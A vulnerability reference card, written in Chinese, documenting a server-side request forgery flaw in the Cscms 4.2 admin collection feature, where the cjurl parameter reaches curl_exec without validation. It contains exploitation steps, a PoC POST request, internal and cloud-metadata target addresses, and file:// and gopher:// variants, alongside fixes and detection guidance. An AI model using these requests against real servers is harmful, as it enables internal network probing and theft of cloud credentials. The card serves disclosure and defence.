---
id: web-generic-ssrf-cscms-admin-collect-cjurl-curl
title: Cscms 4.2 后台采集功能 cjurl 参数经 Caiji::str/htmlall 进 curl_exec：多处采集调用点均可 SSRF
type: scenario
domain: web
path: web/generic/ssrf
technique: cscms-collect-cjurl-curl-ssrf
aliases:
- Cscms SSRF
- 采集功能 SSRF
- cjurl SSRF
- Caiji::str
- htmlall curl
- 后台采集项目管理
tags:
- php
- ssrf
- curl
- cms
- source-audit
- cscms
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: Cscms 4.2（原文审计版本）
verification:
  verified_by: verifier-V843
  verified_at: '2026-11-16T03:24:21+08:00'
  notes: 已对照原文与24张图核对；Collect->add 的 cjurl post、str_replace {id}、caiji->str->htmlall(curl_exec)、无 FOLLOWLOCATION、python3 http.server 收到 GET、PoC 参数与 img06 完全一致；img12 显示 Collect.php 内 10 处 caiji->str 调用与卡片描述相符；已理顺 redirect 表述。affected_versions 原文明确写版本4.2，已按原文标记 Cscms 4.2（原文审计版本）
---

## 一句话结论

Cscms 4.2 后台「工具 → 采集项目管理 → 新增项目」的采集功能把 POST 参数 `cjurl` 经 `Collect->add` 传入 `$this->caiji->str()`，后者调用 `htmlall()` 用 cURL 请求该 URL 并返回内容；`cjurl` 没有任何协议/主机/内网地址校验，攻击者（后台管理员）可让服务器请求任意 URL，原文用 `cjurl=http://127.0.0.1:8000` 在本地 HTTP 服务上收到请求验证 SSRF。`Caiji::str` 在 Collect.php 中有十几处调用点，同类采集入口普遍存在该问题。

## 原理

- **调用链**：`upload/plugins/sys/admin/Collect.php` 的 `Collect->add`：
  - `$datas['cjurl'] = $this->input->post('cjurl', true);`
  - `$cjurl = str_replace('{id}', $datas['ksid'], $datas['cjurl']);`
  - `$neir = $this->caiji->str($cjurl, $datas['code']);`
- **Caiji::str**（`upload/cscms/app/libraries` 下）：`$neir = htmlall($url);`，如 `code!=utf-8` 再转码。
- **htmlall**：优先 cURL 模式——
  - `curl_init(); curl_setopt($curl, CURLOPT_URL, $url);`
  - `CURLOPT_USERAGENT` 取当前请求的 User-Agent、`CURLOPT_AUTOREFERER=1`、`CURLOPT_TIMEOUT=10`、`CURLOPT_HEADER=0`、`CURLOPT_RETURNTRANSFER=1`、`CURLOPT_SSL_VERIFYPEER=false`、`CURLOPT_SSL_VERIFYHOST=false`，然后 `curl_exec($curl)`；
  - 无 cURL 时回退 `@file_get_contents($url)`。
- **为什么是 SSRF**：URL 完全由请求参数控制，只做了 `str_replace('{id}', ...)` 占位替换，没有协议白名单、域名/IP 白名单、内网地址过滤，也没有禁止重定向到内网（代码未启用 `CURLOPT_FOLLOWLOCATION`，cURL 默认不跟随 3xx，重定向型变体受限，但可直接请求内网目标）。请求由 Web 服务器发起，可访问攻击者浏览器无法直达的内网地址与云元数据。
- **返回值可见**：采集结果 `$neir` 会进入采集入库流程/页面，原文通过自有 HTTP 服务的访问日志确认请求到达；若目标内网服务返回内容，也会被采集结果带回（盲 SSRF 与回显 SSRF 均可利用）。
- **同类点**：`Collect.php` 中 `$this->caiji->str(...)` 有 10 余处调用（第 120、213、286、290、300、303、349、398、444 行等），参数分别来自采集链接、列表链接等，凡是能把 URL 参数拼进采集逻辑的位置都具备同样能力。

## 触发条件

- 攻击者已登录 Cscms 后台（采集功能在 admin 工具菜单下），或后台鉴权可被绕过。
- 目标 PHP 开启 cURL 或 allow_url_fopen；`htmlall` 优先走 cURL。
- 目标服务器与内网/元数据服务网络可达；无出网限制或限制不严。
- 采集配置允许创建项目并提交（原文流程：工具 → 采集项目管理 → 新增项目 → 填目标地址 → 下一步）。

## 利用步骤

1. 登录后台，进入「工具 → 采集项目管理」，新建采集项目。
2. 在「目标地址」填入要探测的地址，如 `http://127.0.0.1:8000`，点击「下一步」。
3. 抓包得到 `POST /admin.php/collect/add?id=0&page=2`，body 形如 `name=a&url=a&code=utf-8&dir=dance&cjurl=http%3A%2F%2F127.0.0.1%3A8000&ksid=1&jsid=1&cfid=0&rkid=0`。
4. 修改 `cjurl` 为目标内网地址/端口（如 `http://192.168.1.10:6379`、`http://169.254.169.254/latest/meta-data/`），重放。
5. 在攻击者控制的服务上观察访问日志确认请求由目标服务器发出；若内网服务有响应，结合采集结果读取返回内容。
6. 可遍历 Collect.php 的其他采集调用点，逐个测试 URL 参数来源。

## PoC

```http
POST /admin.php/collect/add?id=0&page=2 HTTP/1.1
Host: target
Cookie: cscms_session=<后台会话>
Content-Type: application/x-www-form-urlencoded

name=a&url=a&code=utf-8&dir=dance&cjurl=http%3A%2F%2F127.0.0.1%3A8000&ksid=1&jsid=1&cfid=0&rkid=0
```

攻击者侧执行 `python3 -m http.server 8000`，可在日志看到目标发来的 `GET / HTTP/1.1`（原文验证方式）。

## 变体与关联

- 协议变体：cURL 若支持 `file://` 可读本地文件、`gopher://`/`dict://` 可打内网 Redis/MySQL 等服务；`htmlall` 无 cURL 时的 `file_get_contents` 也支持 http/https/ftp 等封装协议。
- 关联：同 CMS 的任意文件写入 getshell 见 `web-php-rce-cscms-plugins-setting-save-rewrite-file-write`，两漏洞均属后台功能缺少服务端校验。
- 关联：云环境优先尝试元数据地址（见 `cloud/metadata` 目录）；内网服务结合 gopher 打 Redis 的用法见 SSRF 目录中相关卡。
- 边界：后台不可达、cURL 被禁用且 allow_url_fopen 关闭、出站防火墙限制、采集功能被移除时失效。

## 检测与防御

- 修复：对采集 URL 使用协议白名单（仅 http/https）、域名/IP 白名单，解析后校验目标 IP 不属于内网/回环/链路本地/元数据段，禁止跟随重定向或对重定向逐跳校验。
- 禁用不必要的 cURL 协议（`CURLOPT_PROTOCOLS` 限制），关闭 `allow_url_fopen` 回退，出站流量统一走代理并审计。
- 检测：后台采集接口出现内网 IP、`127.0.0.1`、`169.254.169.254`、`file://`、`gopher://` 等参数；Web 进程向非常规端口发起的 HTTP 请求；采集请求频率与目标分布异常。
- 加固：采集功能最小权限运行，限制可采集的域名范围；对采集结果与错误做审计。
